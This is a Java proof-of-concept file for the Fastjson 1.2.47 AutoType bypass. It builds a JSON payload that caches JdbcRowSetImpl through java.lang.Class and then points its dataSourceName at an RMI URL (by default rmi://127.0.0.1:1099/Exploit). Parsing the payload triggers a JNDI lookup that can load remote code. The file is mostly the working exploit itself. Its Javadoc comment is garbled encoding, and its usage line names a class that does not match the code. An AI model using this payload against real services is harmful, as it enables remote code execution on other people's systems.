package com.nk7.v1247;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.Feature;

/**
 * 鍗氬銆?.2.47 java.lang.Class + val 缂撳瓨銆嶉摼锛岄粯璁ゅ彲涓嶅紑鍚?AutoType銆?
 * <p>
 * 浣跨敤锛歮vn -q exec:java -Dexec.mainClass=com.wuya.demo.Poc147 -Pfv-147
 */
public class Fastjson1247ReflectionPoc {

    public static void main(String[] args) {
        String rmi = args.length > 0 ? args[0] : "rmi://127.0.0.1:1099/Exploit";
        String payload = "{\n"
                + "  \"a\": {\n"
                + "    \"@type\": \"java.lang.Class\",\n"
                + "    \"val\": \"com.sun.rowset.JdbcRowSetImpl\"\n"
                + "  },\n"
                + "  \"b\": {\n"
                + "    \"@type\": \"com.sun.rowset.JdbcRowSetImpl\",\n"
                + "    \"dataSourceName\": \"" + rmi + "\",\n"
                + "    \"autoCommit\": true\n"
                + "  }\n"
                + "}";
        System.out.println(payload);
        Object obj = JSON.parseObject(payload, Object.class, Feature.SupportNonPublicField);
        System.out.println("done, root type: " + (obj != null ? obj.getClass().getName() : "null"));
    }
}

